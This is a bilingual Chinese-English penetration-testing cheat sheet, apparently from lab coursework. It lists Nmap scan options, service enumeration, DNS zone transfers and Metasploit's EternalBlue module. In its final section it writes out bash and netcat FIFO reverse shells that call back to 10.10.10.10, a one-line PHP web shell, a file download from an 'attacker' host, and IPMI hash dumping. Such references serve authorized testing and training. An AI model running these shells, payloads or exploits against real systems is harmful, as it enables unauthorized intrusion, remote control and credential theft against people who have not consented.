 # 渗透测试与信息收集工具手册（中英文对照）
 
 ## 目录
 - [Nmap 网络枚举](#nmap-网络枚举)
 - [基础系统与连接工具](#基础系统与连接工具)
 - [Web 信息收集](#web-信息收集)
 - [服务专项枚举](#服务专项枚举)
   - [FTP](#ftp)
   - [SMB](#smb)
   - [DNS](#dns)
   - [SNMP](#snmp)
   - [数据库与远程管理](#数据库与远程管理)
 - [漏洞利用与后渗透](#漏洞利用与后渗透)
 - [文件传输与 Shell 管理](#文件传输与-shell-管理)
 
 ---
 
 ## Nmap 网络枚举
 
 ### 扫描选项（Scanning Options）
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `nmap 10.10.10.0/24` | 扫描目标网段 | Target network range |
 | `-sn` | 禁用端口扫描，仅进行主机发现（Ping 扫描） | Disables port scanning |
 | `-Pn` | 跳过 ICMP Ping 检测，假设所有主机在线 | Disables ICMP Echo Requests |
 | `-n` | 禁用 DNS 反向解析，加快扫描速度 | Disables DNS Resolution |
 | `-PE` | 使用 ICMP Echo Request 进行主机探测 | Performs the ping scan using ICMP Echo Requests |
 | `--packet-trace` | 显示所有发送和接收的数据包 | Shows all packets sent and received |
 | `--reason` | 显示每个端口状态的判定原因 | Displays the reason for a specific result |
 | `--disable-arp-ping` | 禁用 ARP Ping（适用于非本地网段） | Disables ARP Ping Requests |
 | `--top-ports=<num>` | 扫描最常用的 `<num>` 个端口 | Scans the specified top ports that are most frequent |
 | `-p-` | 扫描全部 65535 个端口 | Scan all ports |
 | `-p22-110` | 扫描 22 到 110 之间的端口 | Scan all ports between 22 and 110 |
 | `-p22,25` | 仅扫描指定端口（如 22 和 25） | Scans only the specified ports 22 and 25 |
 | `-F` | 快速扫描 Top 100 常用端口 | Scans top 100 ports |
 
 ### 扫描类型（Scan Types）
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `-sS` | TCP SYN 扫描（半开扫描，隐蔽性强） | Performs a TCP SYN-Scan |
 | `-sA` | TCP ACK 扫描（用于判断防火墙规则） | Performs a TCP ACK-Scan |
 | `-sU` | UDP 扫描（较慢，但可发现 DNS、SNMP 等服务） | Performs a UDP Scan |
 | `-sV` | 服务版本探测 | Scans the discovered services for their versions |
 | `-sC` | 使用默认脚本进行扫描（等价于 `--script=default`） | Perform a Script Scan with scripts categorized as "default" |
 | `--script <script>` | 使用指定 NSE 脚本进行扫描 | Performs a Script Scan using the specified scripts |
 | `-O` | 操作系统指纹识别 | Performs an OS Detection Scan |
 | `-A` | 启用全面扫描（含 OS、服务、脚本、traceroute） | Performs OS Detection, Service Detection, and traceroute |
 
 ### 高级选项（Advanced Options）
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `-D RND:5` | 使用 5 个随机诱饵 IP 进行扫描，隐藏真实来源 | Sets number of random decoys |
 | `-e <iface>` | 指定用于扫描的网络接口 | Specifies the network interface |
 | `-S 10.10.10.200` | 伪造源 IP 地址（需配合路由） | Specifies the source IP address |
 | `-g <port>` | 伪造源端口 | Specifies the source port |
 | `--dns-server <ns>` | 使用指定 DNS 服务器进行解析 | DNS resolution using a specified name server |
 
 ### 输出选项（Output Options）
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `-oA filename` | 以所有格式（正常、grepable、XML）保存结果 | Stores results in all available formats |
 | `-oN filename` | 以普通文本格式保存 | Stores results in normal format |
 | `-oG filename` | 以 grep 友好格式保存 | Stores results in "grepable" format |
 | `-oX filename` | 以 XML 格式保存（适合自动化处理） | Stores results in XML format |
 
 ### 性能调优（Performance Options）
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `--max-retries <num>` | 设置端口扫描重试次数 | Sets number of retries for scans |
 | `--stats-every=5s` | 每 5 秒显示扫描进度 | Displays scan status every 5 seconds |
 | `-v` / `-vv` | 显示详细输出（-vv 更详细） | Displays verbose output |
 | `--min-rate 300` | 设置每秒最少发包速率 | Sets number of packets sent simultaneously |
 | `-T<0-5>` | 使用预设时序模板（0=最慢，5=最快） | Specifies timing template |
 
 ---
 
 ## 基础系统与连接工具
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `sudo openvpn user.ovpn` | 连接 OpenVPN | Connect to VPN |
 | `ip a` 或 `ifconfig` | 查看本机 IP 地址 | Show our IP address |
 | `netstat -rn` | 查看通过 VPN 可访问的路由 | Show networks accessible via the VPN |
 | `ssh user@10.10.10.10` | SSH 登录远程服务器 | SSH to a remote server |
 | `ftp 10.129.42.253` | 连接 FTP 服务 | FTP to a remote server |
 | `tmux` | 启动终端复用器 | Start tmux |
 | `vim file` | 用 Vim 编辑文件 | Open file with vim |
 | `:wq` | 保存并退出 Vim | Write and quit |
 
 ---
 
 ## Web 信息收集
 
 ### 被动侦察（Passive Reconnaissance）
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `whois example.com` | 查询域名注册信息 | Retrieve domain ownership info |
 | `dig example.com A` | 查询 A 记录（IPv4 地址） | Query A record (maps hostname to IPv4) |
 | `dig @ns1.example.com example.com axfr` | 尝试 DNS 区域传输（AXFR） | Attempt DNS zone transfer |
 | `curl -s 'https://crt.sh/?q=%25.example.com&output=json' \| jq -r '.[].name_value' \| sed 's/\*\.//g' \| sort -u` | 从 Certificate Transparency 日志提取子域名 | Extract subdomains from CT logs |
 | `site:example.com intitle:"index of"` | 使用 Google Dork 搜索特定内容 | Use search engine operators for OSINT |
 
 ### 主动侦察（Active Reconnaissance）
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `gobuster dir -u http://10.10.10.121/ -w /usr/share/wordlists/common.txt` | 目录爆破 | Run directory brute-force scan |
 | `gobuster dns -d inlanefreight.com -w subdomains.txt` | 子域名爆破 | Run subdomain brute-force |
 | `gobuster vhost -u http://192.0.2.1 -w hostnames.txt` | 虚拟主机发现 | Enumerate virtual hosts |
 | `curl -IL https://www.target.com` | 获取网站响应头（Banner） | Grab website banner |
 | `whatweb 10.10.10.121` | 识别 Web 技术栈 | List webserver/framework details |
 | `curl http://target/robots.txt` | 查看 robots.txt 文件 | List potential hidden directories |
 
 ---
 
 ## 服务专项枚举
 
 ### FTP
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `ftp <IP>` | 交互式连接 FTP 服务 | Interact with FTP service |
 | `nc -nv <IP> 21` | 使用 Netcat 连接 FTP 端口 | Interact with FTP using Netcat |
 | `wget -m --no-passive ftp://anonymous:anonymous@<target>` | 匿名下载 FTP 服务器所有文件 | Download all files via anonymous FTP |
 
 ### SMB
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `smbclient -N -L //<IP>` | 空会话列出 SMB 共享 | Null session authentication on SMB |
 | `smbclient //<IP>/<share>` | 连接指定 SMB 共享 | Connect to a specific SMB share |
 | `rpcclient -U "" <IP>` | 使用 RPC 与目标交互 | Interaction using RPC |
 | `smbmap -H <IP>` | 枚举 SMB 共享 | Enumerating SMB shares |
 | `crackmapexec smb <IP> --shares -u '' -p ''` | 使用空会话枚举共享 | Enumerate shares with null session |
 | `enum4linux-ng.py <IP> -A` | 全面 SMB 枚举 | SMB enumeration using enum4linux |
 
 ### DNS
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `dig ns <domain> @<ns>` | 向指定 NS 查询 NS 记录 | NS request to specific nameserver |
 | `dig axfr <domain> @<ns>` | 尝试区域传输 | AXFR request |
 | `dnsenum --dnsserver <ns> --enum -f subdomains.list <domain>` | 子域名爆破 | Subdomain brute-forcing |
 
 ### SNMP
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `snmpwalk -v2c -c public <IP> 1.3.6.1.2.1.1.5.0` | 查询设备主机名（OID） | Query OIDs using snmpwalk |
 | `onesixtyone -c community-strings.list <IP>` | 社区字符串爆破 | Brute-force SNMP community strings |
 | `braa public@<IP>:.1.*` | 批量 OID 探测 | Bruteforce SNMP OIDs |
 
 ### 数据库与远程管理
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `mysql -u<user> -p<password> -h<IP>` | 登录 MySQL 服务器 | Login to MySQL server |
 | `mssqlclient.py <user>@<IP> -windows-auth` | 使用 Windows 身份验证登录 MSSQL | Login using Windows auth |
 | `./odat.py all -s <IP>` | 扫描 Oracle 服务 | Gather Oracle info |
 | `sqlplus <user>/<pass>@<IP>/<db>` | 登录 Oracle 数据库 | Login to Oracle DB |
 | `ssh <user>@<IP>` | SSH 登录 | SSH login |
 | `ssh -i private.key <user>@<IP>` | 密钥登录 | Key-based SSH login |
 | `ssh-audit.py <IP>` | SSH 安全审计 | SSH security audit |
 | `xfreerdp /u:<user> /p:"<pass>" /v:<IP>` | RDP 登录 | RDP login |
 | `evil-winrm -i <IP> -u <user> -p <pass>` | WinRM 登录 | WinRM login |
 | `wmiexec.py <user>:<pass>@<IP> "whoami"` | WMI 命令执行 | WMI command execution |
 | `msf6 use auxiliary/scanner/ipmi/ipmi_version` | IPMI 版本检测 | IPMI version detection |
 | `msf6 use auxiliary/scanner/ipmi/ipmi_dump_hashes` | 提取 IPMI 哈希 | Dump IPMI hashes |
 
 ---
 
 ## 漏洞利用与后渗透
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `searchsploit openssh 7.2` | 搜索公开漏洞 | Search public exploits |
 | `msfconsole` | 启动 Metasploit | Start Metasploit Framework |
 | `use exploit/windows/smb/ms17_010_psexec` | 使用 EternalBlue 模块 | Use MS17-010 exploit |
 | `set RHOSTS 10.10.10.40` | 设置目标 IP | Set target IP |
 | `check` | 检查目标是否易受攻击 | Test if vulnerable |
 | `exploit` | 执行漏洞利用 | Run the exploit |
 
 ---
 
 ## 文件传输与 Shell 管理
 
 ### 反弹 Shell 与绑定 Shell
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `nc -lvnp 1234` | 本地监听反弹 Shell | Start netcat listener |
 | `bash -c 'bash -i >& /dev/tcp/10.10.10.10/1234 0>&1'` | Bash 反弹 Shell | Send reverse shell |
 | `rm /tmp/f; mkfifo /tmp/f; cat /tmp/f \| /bin/sh -i 2>&1 \| nc 10.10.10.10 1234 > /tmp/f` | 经典 FIFO 反弹 Shell | Classic reverse shell using named pipe |
 | `nc 10.10.10.1 1234` | 连接绑定 Shell | Connect to bind shell |
 
 ### Shell 升级
 ```bash
 python3 -c 'import pty; pty.spawn("/bin/bash")'
 ```
 
 ### WebShell
 ```php
 <?php system($_GET['cmd']); ?>
 ```
 ```bash
 curl http://SERVER/shell.php?cmd=id
 ```
 
 ### 文件传输
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `python3 -m http.server 8000` | 启动本地 HTTP 服务器 | Start local web server |
 | `wget http://10.10.14.1:8000/file` | 从攻击机下载文件 | Download file from attacker |
 | `scp file user@host:/tmp/` | 通过 SCP 上传文件 | Transfer file via SCP |
 | `base64 file` → `echo "..."\| base64 -d > file` | Base64 编码/解码传输 | Encode/decode file via base64 |
 
 ### 权限提升
 | 命令 | 说明（中文） | Description (English) |
 |------|--------------|------------------------|
 | `./linpeas.sh` | 运行 Linux 权限提升枚举脚本 | Enumerate privilege escalation vectors |
 | `sudo -l` | 列出当前用户可执行的 sudo 命令 | List available sudo privileges |
 | `sudo su -` | 切换到 root（如有权限） | Switch to root user |
 | `ssh-keygen -f key` → 添加公钥到 `authorized_keys` | 生成 SSH 密钥对实现免密登录 | Create SSH key for passwordless login |
